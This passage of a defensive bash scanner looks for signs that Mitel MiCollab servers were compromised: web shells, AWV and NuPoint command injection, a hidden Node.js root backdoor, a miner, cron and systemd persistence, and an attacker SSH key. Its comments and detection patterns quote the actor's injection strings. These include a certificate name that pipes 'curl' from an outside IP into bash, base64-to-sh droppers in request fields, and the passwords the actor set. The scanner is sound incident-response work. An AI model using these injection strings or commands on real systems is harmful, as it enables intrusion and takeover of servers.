  | sed -E 's/^\[::ffff:([0-9.]+)\]/\1/' | grep -Ev '^(10\.|127\.|192\.168\.|172\.(1[6-9]|2[0-9]|3[01])\.|169\.254\.|\[?::1|\[?fe80|\[?fd)' > "$EV/outbound-public.txt"
if [ -s "$EV/outbound-public.txt" ]; then
  finding INFO NET "Established sessions to public addresses: $(wc -l < "$EV/outbound-public.txt"). Accenture: a compromised MiCollab held HTTPS to an unfamiliar host round the clock. Check each against your MBG, SIP trunk, CloudLink, Microsoft and licensing hosts."
  awk '{print $1}' "$EV/outbound-public.txt" | sed -E 's/:[0-9]+$//' | sort | uniq -c | sort -rn | head -n 10 | sed 's/^/        /' | tee -a "$REPORT"
fi

#------------------------------------------------------------------------------
# 4. Web exploitation and web shell in the web logs
#------------------------------------------------------------------------------
section "4. Web exploitation and web shell (web logs)"
# 4.1 Web shell: /pictures/*/shell.asp?c=<command> (shell.jsp also tried)
win '(tolower($4) ~ /\/pictures\// && tolower($4) ~ /\.(asp|aspx|jsp|jspx|cgi|php|pl|py|sh)([?;\/]|$)/) || tolower($4) ~ /\/shell\.(asp|jsp)/ || (tolower($4) ~ /\/pictures\// && $4 ~ /[?&]c=/)' \
  | fmt > "$EV/web-shell-requests.txt"
if [ -s "$EV/web-shell-requests.txt" ]; then
  # fmt columns: date time ip method status uri ...; a 2xx means the file was there.
  # Probes outside /pictures/ (/shell.jsp, /jsp/shell.jsp ...) are generic
  # Internet web-shell scanners; this actor's shell lives under /pictures/.
  awk '$5 ~ /^2/' "$EV/web-shell-requests.txt" > "$EV/web-shell-answered.txt"
  grep -i ' /*pictures/' "$EV/web-shell-requests.txt" > "$EV/web-shell-pictures.txt"
  ws_n=$(wc -l < "$EV/web-shell-requests.txt"); ws_ok=$(wc -l < "$EV/web-shell-answered.txt"); ws_pic=$(wc -l < "$EV/web-shell-pictures.txt")
  ws_st=$(awk '{print $5}' "$EV/web-shell-requests.txt" | sort | uniq -c | sort -rn | awk '{printf "%s%s x%s", (NR>1?", ":""), $2, $1}')
  if [ "$ws_ok" -gt 0 ]; then
    finding CRIT WEBSHELL-LOG "$ws_ok of $ws_n request(s) for shell.asp/shell.jsp or scripts under /pictures/ were ANSWERED (2xx): the web shell existed (statuses: $ws_st)"
    sample "$EV/web-shell-answered.txt" 10
  elif [ "$ws_pic" -gt 0 ]; then
    finding HIGH WEBSHELL-LOG "$ws_pic request(s) probing for this actor's web shell under /pictures/, none answered with 2xx (all web-shell probes: $ws_st). Someone is looking for it; on this server's logs it was not there. Check the proxy/MBG logs and section 5."
    sample "$EV/web-shell-pictures.txt" 5
  else
    finding INFO WEBSHELL-LOG "$ws_n generic web-shell probe(s) (/shell.jsp, /shell.aspx ... not under /pictures/), none answered (statuses: $ws_st): Internet scanning, not this actor's pattern"
    sample "$EV/web-shell-requests.txt" 3
  fi
  say "        sources: $(awk '{print $3}' "$EV/web-shell-requests.txt" | sort | uniq -c | sort -rn | head -n 5 | awk '{printf "%s (%s)  ", $2, $1}')"
else
  finding OK WEBSHELL-LOG "No web-shell requests (/pictures/*/shell.asp, shell.jsp, scripts under /pictures/)"
fi
# 4.2 Exploitation pattern: POSTs to AWV CGIs under /awcuser/cgi-bin/, then
# requests for new files under /pictures/ from the same source
win '$3=="POST" && tolower($4) ~ /^\/+awcuser\/+cgi-bin\//' | fmt > "$EV/web-awcuser-cgi-posts.txt"
if [ -s "$EV/web-awcuser-cgi-posts.txt" ]; then
  finding WARN AWV-CGI "$(wc -l < "$EV/web-awcuser-cgi-posts.txt") POSTs to /awcuser/cgi-bin/ in the window. Normal portal use does this too: check the sources below are your users."
  awk '{print $3}' "$EV/web-awcuser-cgi-posts.txt" | sort | uniq -c | sort -rn | head -n 10 | sed 's/^/        sources: /' | tee -a "$REPORT"
fi
"$AWK" -F'|' -v s="$SINCE_EPOCH" '
  $1=="" || $1<s { next }
  $3=="POST" && $5 ~ /^2/ && tolower($4) ~ /^\/+awcuser\/+cgi-bin\// { post[$2]=$1; next }
  tolower($4) ~ /\/pictures\// && ($2 in post) && $1-post[$2] <= 3600 { print }' "$WEBALL" | fmt > "$EV/web-cgi-then-pictures.txt"
if [ -s "$EV/web-cgi-then-pictures.txt" ]; then
  finding HIGH AWV-CGI "Source(s) with a successful POST to /awcuser/cgi-bin/ that then requested files under /pictures/ within an hour (Accenture's exploitation pattern)"
  sample "$EV/web-cgi-then-pictures.txt" 10
else
  finding OK AWV-CGI "No /awcuser/cgi-bin/ POST followed by /pictures/ requests from the same source"
fi
# 4.3 Successful non-image requests under /pictures/
win 'tolower($4) ~ /\/pictures\// && $5 ~ /^2/ && tolower($4) !~ /\.(jpe?g|png|gif|bmp|ico|svg|webp)([?;]|$)/' | fmt \
  | grep -vxF -f "$EV/web-shell-requests.txt" > "$EV/web-pictures-non-image.txt"
[ -s "$EV/web-pictures-non-image.txt" ] && { finding HIGH WEBSHELL-LOG "Successful non-image requests under /pictures/"; sample "$EV/web-pictures-non-image.txt"; }
# 4.4 User agent of the web-shell commands (supporting only)
# Only requests for /pictures/ or /awcuser/ count; curl/8.14.1 is common in
# Internet-wide scanning too (e.g. /a2billing/, /apply.cgi)
win '$6 ~ /^curl\/8\.14\.1/' | fmt > "$EV/web-ua-curl-8.14.1.txt"
grep -Ei ' /+(pictures|awcuser)/' "$EV/web-ua-curl-8.14.1.txt" > "$EV/web-ua-curl-8.14.1-awv.txt"
if [ -s "$EV/web-ua-curl-8.14.1-awv.txt" ]; then
  finding HIGH UA "curl/8.14.1 (the web-shell client, supporting indicator) requesting /pictures/ or /awcuser/: $(wc -l < "$EV/web-ua-curl-8.14.1-awv.txt") requests"
  sample "$EV/web-ua-curl-8.14.1-awv.txt" 8
elif [ -s "$EV/web-ua-curl-8.14.1.txt" ]; then
  finding INFO UA "curl/8.14.1 seen $(wc -l < "$EV/web-ua-curl-8.14.1.txt") time(s), none for /pictures/ or /awcuser/ (looks like generic Internet scanning; evidence/web-ua-curl-8.14.1.txt)"
fi
# 4.5 Server Manager access (a VPN browser hit the login page a minute before
# the exploitation; admin sessions that don't match known admins)
win 'tolower($4) ~ /^\/+server-manager/' | "$AWK" '{print $0}' > "$EV/web-server-manager.raw"
if [ -s "$EV/web-server-manager.raw" ]; then
  fmt < "$EV/web-server-manager.raw" > "$EV/web-server-manager.txt"
  finding INFO SERVER-MANAGER "Server Manager requests in the window: $(wc -l < "$EV/web-server-manager.txt"). Check every source is a known administrator."
  awk -F'|' '{print $2}' "$EV/web-server-manager.raw" | sort | uniq -c | sort -rn | head -n 10 | sed 's/^/        sources: /' | tee -a "$REPORT"
fi
rm -f "$EV/web-server-manager.raw"
# [I] Exact indicators from compromised MiCollab servers (Dec 2026)
# 4.6 The actor's vcs_call command injection: a shell substitution in legid
# (legid=$( (echo <base64>|base64 -d|sh) 2>&1 | curl ... )), or a command after
# a separator (legid=;echo ...). A real legid is a number.
win 'tolower($4) ~ /\/awcuser\/+cgi-bin\/+vcs_call/ && tolower($4) ~ /legid=[^&]*(\$\(|%24%28|%24\(|;|%3b|`|%60|%7c)/' | fmt > "$EV/web-vcs-call-legid-injection.txt"
if [ -s "$EV/web-vcs-call-legid-injection.txt" ]; then
  finding HIGH AWV-INJECT "$(wc -l < "$EV/web-vcs-call-legid-injection.txt") vcs_call request(s) with a shell command in legid (the actor's AWV injection payload)"
  sample "$EV/web-vcs-call-legid-injection.txt" 5
fi
# 4.7 The actor's AWV probe markers: registeredList.cgi?name=awvprobe,
# vcs_call ...call_callid=awvpoc, and the "awv-probe" user agent
win 'tolower($4 " " $6) ~ /awvprobe|awvpoc|awv-probe/' | fmt > "$EV/web-awv-probe-markers.txt"
if [ -s "$EV/web-awv-probe-markers.txt" ]; then
  finding HIGH AWV-TOOL "$(wc -l < "$EV/web-awv-probe-markers.txt") request(s) with the actor's AWV probe markers (awvprobe, awvpoc, 'awv-probe' user agent)"
  sample "$EV/web-awv-probe-markers.txt" 8
fi
# 4.8 The awvhelp.jsp web shell (planted into Tomcat contexts such as
# /portal/, /awcwss/, /npm-pwg/, /MiCollabMeeting/)
win 'tolower($4) ~ /\/\.?awvhelp\.jsp/' | fmt > "$EV/web-awvhelp.txt"
if [ -s "$EV/web-awvhelp.txt" ]; then
  if awk '$5 ~ /^2/' "$EV/web-awvhelp.txt" | grep -q .; then
    finding CRIT WEBSHELL-LOG "awvhelp.jsp web shell ANSWERED 2xx: $(awk '$5 ~ /^2/' "$EV/web-awvhelp.txt" | wc -l) of $(wc -l < "$EV/web-awvhelp.txt") request(s). Requests from 127.0.0.1 mean code was already running on the server."
    awk '$5 ~ /^2/' "$EV/web-awvhelp.txt" | head -n 10 | cut -c1-300 | sed 's/^/        /' | tee -a "$REPORT"
  else
    finding INFO WEBSHELL-LOG "$(wc -l < "$EV/web-awvhelp.txt") probe(s) for the awvhelp.jsp web shell, none answered 2xx"
    sample "$EV/web-awvhelp.txt" 3
  fi
fi
# 4.9 Addresses that exploited AWC / NuPoint on compromised servers (Tor exits
# left out: they are shared)
win '$2 ~ /'"$IR_EXPLOIT_SRC_RE"'/' | fmt > "$EV/web-known-exploit-sources.txt"
if [ -s "$EV/web-known-exploit-sources.txt" ]; then
  finding HIGH IR-SOURCE "$(wc -l < "$EV/web-known-exploit-sources.txt") request(s) from addresses that exploited AWC / NuPoint on compromised MiCollab servers: $(awk '{print $3}' "$EV/web-known-exploit-sources.txt" | sort | uniq -c | sort -rn | head -n 8 | awk '{printf "%s%s (%s)", (NR>1?", ":""), $2, $1}')"
  sample "$EV/web-known-exploit-sources.txt" 8
fi

#------------------------------------------------------------------------------
# 5. Web shell and Java tooling on disk
#------------------------------------------------------------------------------
section "5. Web shell and Java tooling on disk"
SCRIPT_EXT_RE='\.(asp|aspx|jsp|jspx|php[0-9]?|phtml|cgi|pl|py|sh|jar|class|exp)$'
working "Searching the disk for Pictures folders"
PICDIRS=$(find / -xdev \( -path /proc -o -path /sys -o -path /dev -o -path /run -o -path "$OUT" -o -path /usr/share/doc -o -path /usr/share/texlive \
           -o -path /usr/share/texmf -o -path /usr/share/icons -o -path /usr/share/backgrounds -o -path '/usr/lib*/python*' \) -prune \
           -o -type d -iname pictures -print 2>/dev/null)
progress_done
: > "$EV/pictures-findings.txt"
for d in $PICDIRS; do
  find "$d" -type f 2>/dev/null | while IFS= read -r f; do
    if echo "$f" | grep -Eiq "$SCRIPT_EXT_RE"; then
      echo "SCRIPT   $f"
    elif echo "$f" | grep -Eiq "$JDBC_RE"; then
      echo "JDBC     $f"
    elif have file; then
      t=$(ftype "$f")
      case "$t" in *image*|*bitmap*|*icon*|empty) ;; *) echo "NONIMAGE $f | $t" ;; esac
    elif ! echo "$f" | grep -Eiq '\.(jpe?g|png|gif|bmp|ico|svg|webp)$'; then
      echo "NONIMAGE $f | (extension only)"
    fi
  done >> "$EV/pictures-findings.txt"
  # Java working directories inside picture folders (the database-dump tooling)
  find "$d" -mindepth 1 -type d \( -iname '*java*' -o -iname 'lib' -o -iname 'bin' -o -iname 'tmp' -o -iname '.*' \) 2>/dev/null | sed 's/^/DIR      /' >> "$EV/pictures-findings.txt"
done
say "pictures directories: ${PICDIRS:-none found}"
if grep -q '^SCRIPT' "$EV/pictures-findings.txt"; then
  finding CRIT WEBSHELL-DISK "Script files inside a pictures directory (the shell.asp web shell)"
  sample "$EV/pictures-findings.txt" 15
elif grep -q '^\(JDBC\|DIR\)' "$EV/pictures-findings.txt"; then
  finding HIGH WEBSHELL-DISK "JDBC drivers or Java working directories inside a pictures directory (the actor's database-dump tooling)"
  sample "$EV/pictures-findings.txt" 15
elif [ -s "$EV/pictures-findings.txt" ]; then
  finding WARN WEBSHELL-DISK "Non-image files inside a pictures directory. Check they belong."
  sample "$EV/pictures-findings.txt" 15
else
  finding OK WEBSHELL-DISK "Pictures directories hold only images"
fi
grep -E '^(SCRIPT|JDBC|NONIMAGE)' "$EV/pictures-findings.txt" | head -n 200 | sed -E 's/^[A-Z]+ +//; s/ \| .*//' | while IFS= read -r f; do preserve "$f"; done
if [ "$QUICK" -eq 0 ]; then
  working "Searching the disk for shell.asp / shell.jsp (skip with --quick)"
  find / -xdev \( -path /proc -o -path /sys -o -path "$OUT" \) -prune -o -type f \( -iname 'shell.asp' -o -iname 'shell.jsp' \) -print 2>/dev/null > "$EV/shell-names.txt"
  progress_done
  if [ -s "$EV/shell-names.txt" ]; then
    finding CRIT WEBSHELL-DISK "Files named shell.asp / shell.jsp"; sample "$EV/shell-names.txt" 10
    while IFS= read -r f; do preserve "$f"; done < "$EV/shell-names.txt"
  else
    finding OK WEBSHELL-DISK "No files named shell.asp / shell.jsp"
  fi
fi

#------------------------------------------------------------------------------
# 5b. [I] Persistence and root backdoor found on compromised MiCollab servers
#     (exact names, strings and addresses only)
#------------------------------------------------------------------------------
section "5b. Persistence and root backdoor"
# 5b.1 Crontabs: the .awvc beacon, the awvhelp.jsp re-copy, the /beat
# heartbeat and the actors' servers
mkdir -p "$EV/crontabs"
: > "$EV/cron-hits.txt"
# The backdoor hides in dot files (/etc/cron.d/.<8 hex>), which "*" skips
: > "$EV/cron-hidden.txt"
for f in /var/spool/cron/* /var/spool/cron/.[!.]* /etc/crontab /etc/cron.d/* /etc/cron.d/.[!.]* /etc/cron.hourly/* /etc/cron.daily/* /etc/cron.weekly/* /etc/cron.monthly/*; do
  [ -f "$f" ] || continue
  cp -p -- "$f" "$EV/crontabs/$(echo "${f#/}" | tr / _)" 2>/dev/null
  if grep -HnE -- "$IR_PERSIST_RE" "$f" >> "$EV/cron-hits.txt" 2>/dev/null; then
    preserve "$f"
  else
    case "${f##*/}" in .placeholder) ;; .*) [ -s "$f" ] && { echo "$f | $(grep -vE '^[[:space:]]*(#|$)' "$f" 2>/dev/null | head -n1 | cut -c1-200)" >> "$EV/cron-hidden.txt"; preserve "$f"; } ;; esac
  fi
done
if [ -s "$EV/cron-hits.txt" ]; then
  finding CRIT CRON "Crontab entries with the actors' beacon, backdoor or crypto-miner (.awvc, awvhelp.jsp, /beat?h=, /root/.local/share/.<name>, .mtl28_, xmrig, the actors' servers)"
  sample "$EV/cron-hits.txt" 15
else
  finding OK CRON "No beacon / backdoor / miner entries in crontabs, including hidden files"
fi
[ -s "$EV/cron-hidden.txt" ] && { finding HIGH CRON "Hidden (dot) files in the cron folders: the backdoor starts at boot from files like /etc/cron.d/.<8 hex>. Check them"; sample "$EV/cron-hidden.txt" 10; }
# 5b.1b System services that start the backdoor: its path in any unit, or the
# name shape it uses in /etc/systemd/system (<8 hex>.service)
: > "$EV/systemd-hits.txt"; : > "$EV/systemd-names.txt"
for d in /etc/systemd/system /usr/lib/systemd/system /run/systemd/system; do
  [ -d "$d" ] || continue
  find "$d" -maxdepth 2 -type f \( -name '*.service' -o -name '*.timer' -o -name '*.conf' \) -exec grep -HE -- "$IR_PERSIST_RE" {} + 2>/dev/null >> "$EV/systemd-hits.txt"
done
[ -d /etc/systemd/system ] && find /etc/systemd/system -maxdepth 1 -type f 2>/dev/null | grep -E '/[0-9a-f]{8}\.service$' \
  | while IFS= read -r f; do grep -qF -- "$f:" "$EV/systemd-hits.txt" || echo "$f | $(grep -m1 '^ExecStart=' "$f" 2>/dev/null | cut -c1-200)"; done > "$EV/systemd-names.txt"
if [ -s "$EV/systemd-hits.txt" ]; then
  finding CRIT SYSTEMD "System services that start the actors' backdoor or miner (they run as root at every boot)"
  sample "$EV/systemd-hits.txt" 15
  cut -d: -f1 "$EV/systemd-hits.txt" | sort -u | while IFS= read -r f; do preserve "$f"; done
else
  finding OK SYSTEMD "No system services that start the backdoor or miner"
fi
if [ -s "$EV/systemd-names.txt" ]; then
  finding HIGH SYSTEMD "Services in /etc/systemd/system named like the backdoor's (<8 hex>.service): check them"
  sample "$EV/systemd-names.txt" 10
  sed 's/ | .*//' "$EV/systemd-names.txt" | while IFS= read -r f; do preserve "$f"; done
fi
# 5b.1c Shell startup files: the backdoor adds "(trap '' HUP; <node> <script> &)"
# to /root/.bashrc, so every root login starts it again
: > "$EV/startup-hits.txt"
for h in /root /home/* /var/lib/*; do
  for f in "$h/.bashrc" "$h/.bash_profile" "$h/.bash_login" "$h/.bash_logout" "$h/.profile" "$h/.zshrc"; do
    [ -f "$f" ] && grep -HnE -- "$IR_PERSIST_RE" "$f" >> "$EV/startup-hits.txt" 2>/dev/null
  done
done
for f in /etc/profile /etc/bashrc /etc/profile.d/* /etc/rc.local /etc/rc.d/rc.local; do
  [ -f "$f" ] && grep -HnE -- "$IR_PERSIST_RE" "$f" >> "$EV/startup-hits.txt" 2>/dev/null
done
if [ -s "$EV/startup-hits.txt" ]; then
  finding CRIT STARTUP "Shell startup files that start the actors' backdoor: EVERY login of that user (root: /root/.bashrc) starts it again, including the login used to run this script"
  sample "$EV/startup-hits.txt" 15
  cut -d: -f1 "$EV/startup-hits.txt" | sort -u | while IFS= read -r f; do preserve "$f"; done
else
  finding OK STARTUP "No backdoor lines in shell startup files (.bashrc, .bash_profile, /etc/profile.d ...)"
fi
# 5b.2 The actor's files by name, in the places they were found: the beacon,
# web shell, staging scripts, and scripts / command output in the AWC slides
# folder; plus the XSL the actor replaced (marker NEXRA_RCE)
: > "$EV/ir-files.txt"
for d in /usr/awc/data /var/tmp /tmp /dev/shm /home/tomcat /home/e-smith/awc/slides /var/lib/tomcat*/webapps /usr/share/tomcat*/webapps /opt/intertel/*/webapps; do
  [ -d "$d" ] || continue
  find "$d" -xdev -maxdepth 4 -type f 2>/dev/null | grep -E -- "$IR_FILE_RE" >> "$EV/ir-files.txt"
done
[ -d /home/e-smith/awc/slides ] && find /home/e-smith/awc/slides -xdev -type f -iname '*.xsl' -exec grep -l 'NEXRA_RCE' {} + 2>/dev/null >> "$EV/ir-files.txt"
sort -u -o "$EV/ir-files.txt" "$EV/ir-files.txt"
if [ -s "$EV/ir-files.txt" ]; then
  finding CRIT IR-FILE "The actor's files (.awvc, awvhelp.jsp, .awvm, .ns3q, .f2f.sh, s1.sh, zzres.txt, k8884.sh, p52bae4cb.shtml, NEXRA_RCE XSL, the xmrig / .mtl28_ miner ...): $(wc -l < "$EV/ir-files.txt") (copied to evidence/files)"
  sample "$EV/ir-files.txt" 15
  while IFS= read -r f; do preserve "$f"; done < "$EV/ir-files.txt"
else
  finding OK IR-FILE "None of the actor's known file names in their known places"
fi
# 5b.3 Root Node.js backdoor: its known folder, script, service and autostart
# names, or its C2 (Ethereum contract, fallback domain) inside a file
: > "$EV/backdoor-hits.txt"
for h in /root /home/* /var/lib/*; do
  for d in "$h/.local/share" "$h/.config/systemd/user" "$h/.config/autostart"; do
    [ -d "$d" ] || continue
    find "$d" -maxdepth 3 2>/dev/null | grep -E -- "$IR_BACKDOOR_RE" >> "$EV/backdoor-hits.txt"
    find "$d" -maxdepth 3 -type f -size -5M \( -name '*.js' -o -name '*.service' -o -name '*.desktop' \) -exec grep -lE -- "$IR_DOMAIN_RE|$IR_BACKDOOR_STR" {} + 2>/dev/null >> "$EV/backdoor-hits.txt"
  done
done
sort -u -o "$EV/backdoor-hits.txt" "$EV/backdoor-hits.txt"
if [ -s "$EV/backdoor-hits.txt" ]; then
  finding CRIT BACKDOOR "The root Node.js backdoor: known folder / script / service / autostart names, or its C2 inside a file"
  sample "$EV/backdoor-hits.txt" 15
  while IFS= read -r f; do [ -f "$f" ] && preserve "$f"; done < "$EV/backdoor-hits.txt"
else
  finding OK BACKDOOR "No known backdoor folders, scripts, services or autostart entries"
fi
# 5b.3b The backdoor's random-name shapes, for installs under new names:
#   ~/.local/share/.<8 chars a-z0-9, with a digit>/  (e.g. .7d1ulz6g, .92au5uib)
#     holding its own node binary or a .<10 chars>.js (e.g. .xk0c535syg.js)
#   ~/.config/systemd/user/<12 hex>.service, ~/.config/autostart/<12 hex>.desktop
: > "$EV/backdoor-random.txt"
for h in /root /home/* /var/lib/*; do
  [ -d "$h/.local/share" ] && find "$h/.local/share" -mindepth 1 -maxdepth 1 -type d -name '.*' 2>/dev/null \
    | grep -E '/\.[a-z0-9]{8}$' | grep -E '/\.[a-z]*[0-9]' | while IFS= read -r d; do
        inner=$(find "$d" -maxdepth 4 -regextype posix-extended -type f \( -path '*/bin/node' -o -regex '.*/\.[a-z0-9]{10}\.js' \) 2>/dev/null | head -n 5 | xargs)
        if [ -n "$inner" ]; then echo "CRIT $d | $inner"; else echo "HIGH $d | (no node or .<10 chars>.js inside)"; fi
      done >> "$EV/backdoor-random.txt"
  for d in "$h/.config/systemd/user" "$h/.config/autostart"; do
    [ -d "$d" ] && find "$d" -maxdepth 1 -type f 2>/dev/null | grep -E -- "$IR_RAND_UNIT_RE" | while IFS= read -r f; do
      ex=$(grep -m1 -E '^(Exec|ExecStart)=' "$f" 2>/dev/null | cut -c1-200)
      if echo "$ex" | grep -Eq -- "$IR_RAND_DIR_PATH"; then echo "CRIT $f | $ex"; else echo "HIGH $f | $ex"; fi
    done >> "$EV/backdoor-random.txt"
  done
done
# Leave out what the known-name check already reported
grep -v -F -f <(sed 's/$/ |/' "$EV/backdoor-hits.txt"; echo '^$') "$EV/backdoor-random.txt" > "$EV/backdoor-random.tmp" 2>/dev/null; mv -f "$EV/backdoor-random.tmp" "$EV/backdoor-random.txt"
if grep -q '^CRIT' "$EV/backdoor-random.txt"; then
  finding CRIT BACKDOOR "Backdoor-shaped names under new random names: a hidden ~/.local/share/.<8 chars> folder with its own node or .<10 chars>.js, or a 12-hex service / autostart entry that starts one"
  sample "$EV/backdoor-random.txt" 10
elif [ -s "$EV/backdoor-random.txt" ]; then
  finding HIGH BACKDOOR "Names shaped like the backdoor's (hidden ~/.local/share/.<8 chars> folder, or 12-hex service / autostart entry): check them"
  sample "$EV/backdoor-random.txt" 10
fi
sed -E 's/^[A-Z]+ //; s/ \|.*//' "$EV/backdoor-random.txt" | while IFS= read -r f; do
  if [ -f "$f" ]; then preserve "$f"; else find "$f" -maxdepth 1 -type f -name '.*' 2>/dev/null | head -n 20 | while IFS= read -r g; do preserve "$g"; done; fi
done
# ... and the .<10 chars>.js files found deeper in those folders (not the
# node binary: a stock program, and large)
sed -n 's/^[A-Z]* [^|]* | //p' "$EV/backdoor-random.txt" | tr ' ' '\n' | grep -E '/\.[a-z0-9]{10}\.js$' \
  | while IFS= read -r f; do preserve "$f"; done
# 5b.3c AWC slides files shaped like the actor's: k<4 digits>.sh,
# p<8 hex>.shtml (server-side-include command pages), o<5 digits>.txt
# (command output read back through vcs_access_file.cgi)
: > "$EV/awc-slides-random.txt"
[ -d /home/e-smith/awc/slides ] && find /home/e-smith/awc/slides -xdev -maxdepth 4 -type f 2>/dev/null \
  | grep -E -- "$IR_RAND_SLIDES_RE" | grep -v -x -F -f <(cat "$EV/ir-files.txt"; echo) > "$EV/awc-slides-random.txt"
if grep -Eq '\.(sh|shtml)$' "$EV/awc-slides-random.txt"; then
  finding CRIT AWC-SLIDES "Scripts / .shtml pages in the AWC slides folder named like the actor's (k<4 digits>.sh, p<8 hex>.shtml)"
  sample "$EV/awc-slides-random.txt" 10
elif [ -s "$EV/awc-slides-random.txt" ]; then
  finding HIGH AWC-SLIDES "o<5 digits>.txt files in the AWC slides folder (the actor's command output was named like this): check them"
  sample "$EV/awc-slides-random.txt" 10
fi
while IFS= read -r f; do preserve "$f"; done < "$EV/awc-slides-random.txt"
# 5b.4 The dropper's SSH key (comment awv-persist)
find /root /home /var/lib /usr/awc /opt/intertel /var/tmp /tmp -xdev -maxdepth 5 -name 'authorized_keys*' -type f -exec grep -HnE "awv-persist|$IR_SSH_KEY" {} + 2>/dev/null > "$EV/ssh-key-hits.txt"
if [ -s "$EV/ssh-key-hits.txt" ]; then
  finding CRIT SSH-KEY "The dropper's SSH key (awv-persist) in authorized_keys"; sample "$EV/ssh-key-hits.txt" 10
  cut -d: -f1 "$EV/ssh-key-hits.txt" | sort -u | while IFS= read -r f; do preserve "$f"; done
else
  finding OK SSH-KEY "The dropper's SSH key (awv-persist) is not in any authorized_keys"
fi
# 5b.5 Fake collaboration servers pointing at the actor (read-only query of
# every PostgreSQL database that has intl_collaboration_servers). They re-run
# the attacker's certificate command as root at every restart.
psql_ro() {  # db sql
  if have psql; then
    su -s /bin/sh postgres -c "psql -X -A -t -F '|' -d '$1' -c \"$2\"" 2>/dev/null \
      || psql -X -A -t -F '|' -U postgres -h 127.0.0.1 -d "$1" -c "$2" 2>/dev/null
  fi
}
: > "$EV/collab-servers.txt"
if have psql; then
  for db in $(psql_ro postgres "select datname from pg_database where not datistemplate"); do
    t=$(psql_ro "$db" "select table_schema||'.'||table_name from information_schema.tables where table_name='intl_collaboration_servers'" | head -n1)
    [ -n "$t" ] && psql_ro "$db" "select * from $t" | sed "s|^|$db.$t: |" >> "$EV/collab-servers.txt"
  done
  if [ -s "$EV/collab-servers.txt" ]; then
    # Known addresses, or the shape of the fakes under any address: a public IP
    # in the URL without the AWV service path (/axis2-AWC/), or a description
    # of p<digits> / p$(date ...). The real row is "Local AWV Server".
    "$AWK" -v ip="$(printf '%s' "$IR_IP_RE" | sed 's/\\/\\\\/g')" '
      { l=$0; bad=""; chk=""; host=""
        if (l ~ ip) bad="known actor address"
        if (l ~ /\|p\$\(/ || l ~ /\|p[0-9][0-9][0-9][0-9]+\|/) bad=bad (bad?", ":"") "actor-style name"
        if (match(l, /https?:\/\/[^\/|:]+/)) { host=substr(l,RSTART,RLENGTH); sub(/^https?:\/\//,"",host) }
        awv=(l ~ /\/axis2-AWC\//)
        if (host ~ /^[0-9]+\.[0-9]+\.[0-9]+\.[0-9]+$/ && host !~ /^(10\.|127\.|192\.168\.|169\.254\.|172\.(1[6-9]|2[0-9]|3[01])\.)/) {
          if (awv) chk="public IP address"; else bad=bad (bad?", ":"") "public IP without the AWV path"
        } else if (host!="" && !awv) chk="no AWV path in the URL"
        if (bad!="") print "BAD [" bad "] " l; else if (chk!="") print "CHECK [" chk "] " l }' "$EV/collab-servers.txt" > "$EV/collab-servers-flagged.txt"
    grep '^BAD' "$EV/collab-servers-flagged.txt" > "$EV/collab-servers-bad.txt"
    grep '^CHECK' "$EV/collab-servers-flagged.txt" > "$EV/collab-servers-check.txt"; rm -f "$EV/collab-servers-flagged.txt"
    [ -s "$EV/collab-servers-check.txt" ] && { finding HIGH COLLAB-SRV "intl_collaboration_servers rows that don't look like a normal AWV server: confirm each one is yours"; sample "$EV/collab-servers-check.txt" 10; }
    if [ -s "$EV/collab-servers-bad.txt" ]; then
      finding CRIT COLLAB-SRV "Fake collaboration servers in intl_collaboration_servers (a known actor address, a public IP without the AWV path, or a name like p11624 / p\$(date +%s)): root runs the attacker's command at every restart. Do NOT restart MiCollab services before these rows and the imported certificates are removed."
      sample "$EV/collab-servers-bad.txt" 10
    else
      finding OK COLLAB-SRV "intl_collaboration_servers: $(wc -l < "$EV/collab-servers.txt") row(s), none shaped like the actors' fakes (evidence/collab-servers.txt)"
    fi
  else
    finding INFO COLLAB-SRV "Could not read intl_collaboration_servers (table not found or psql access refused). Check it by hand."
  fi
  # AWC user passwords the actor's scripts set and look for (edib.user_profile)
  n=$(psql_ro edib "select count(*) from user_profile where password in ('V3ilAccess!2026','AwvEject!ZCKQAO')" | head -n1)
  case "$n" in ''|0) ;; *) finding CRIT AWC-PASSWD "$n AWC user(s) in edib.user_profile have a password the actor's scripts set (V3ilAccess!2026 / AwvEject!ZCKQAO)" ;; esac
  # Conferences made with the built-in conference.wizard account: the actors
  # create one to get a valid conference ID for the vcs_call injection
  psql_ro edib "select t::text from call_url t where t::text like '%conference.wizard@local.host%'" > "$EV/conference-wizard.txt"
  if [ -s "$EV/conference-wizard.txt" ]; then
    finding HIGH AWC-CONF "$(wc -l < "$EV/conference-wizard.txt") conference(s) created as conference.wizard@local.host (first field: conference ID). The actors create these for the AWV command injection: check the dates, and delete them in the AWC interface"
    sample "$EV/conference-wizard.txt" 25
  fi
fi
# 5b.6 Certificates whose name is the actor's command, imported by root
# (e-smith-bg: "Successfully added SSL certificate [x;curl -skf 81.90.25.14:8000|bash;#...]")
MSGLOGS=(); for f in /var/log/messages*; do [ -f "$f" ] && MSGLOGS+=("$f"); done
: > "$EV/keystore-cn-injection.txt"
[ ${#MSGLOGS[@]} -gt 0 ] && zcat_all "${MSGLOGS[@]}" | grep -E 'added SSL certificate' \
  | grep -E -- "curl[^]]*\|[[:space:]]*(ba)?sh|$IR_IP_RE" > "$EV/keystore-cn-injection.txt"
if [ -s "$EV/keystore-cn-injection.txt" ]; then
  finding CRIT KEYSTORE "Certificate(s) named 'curl ... | bash' imported into the keystore by root ($(wc -l < "$EV/keystore-cn-injection.txt") times): the fake collaboration-server route to root"
  sample "$EV/keystore-cn-injection.txt" 10
else
  finding OK KEYSTORE "No certificates named 'curl ... | bash' imported (/var/log/messages)"
fi
# 5b.7 NuPoint pwg log: the dropper in the "recording file" name
# ("Install recording file 2;echo <base64>|base64 -d|sh", "...;curl ...")
: > "$EV/nupoint-recording-injection.txt"
for d in /usr/vm/log/pwg /var/log/pwg; do
  [ -d "$d" ] || continue
  for f in "$d"/*; do [ -f "$f" ] && zcat_all "$f" | grep -an -i 'install recording file' | grep -aE -- "base64 +-d|\|[[:space:]]*(ba)?sh|curl|wget|$IR_IP_RE|$IR_STR_RE" | sed "s|^|$f:|"; done
done | cut -c1-500 > "$EV/nupoint-recording-injection.txt"
if [ -s "$EV/nupoint-recording-injection.txt" ]; then
  finding CRIT NUPOINT "The actor's dropper in NuPoint recording file names (installRecordingFile command injection, run as npmsoap): $(wc -l < "$EV/nupoint-recording-injection.txt") lines"
  sample "$EV/nupoint-recording-injection.txt" 8
fi

#------------------------------------------------------------------------------
# 6. Tooling and staging in /tmp
#------------------------------------------------------------------------------
section "6. Tooling and staging in /tmp"
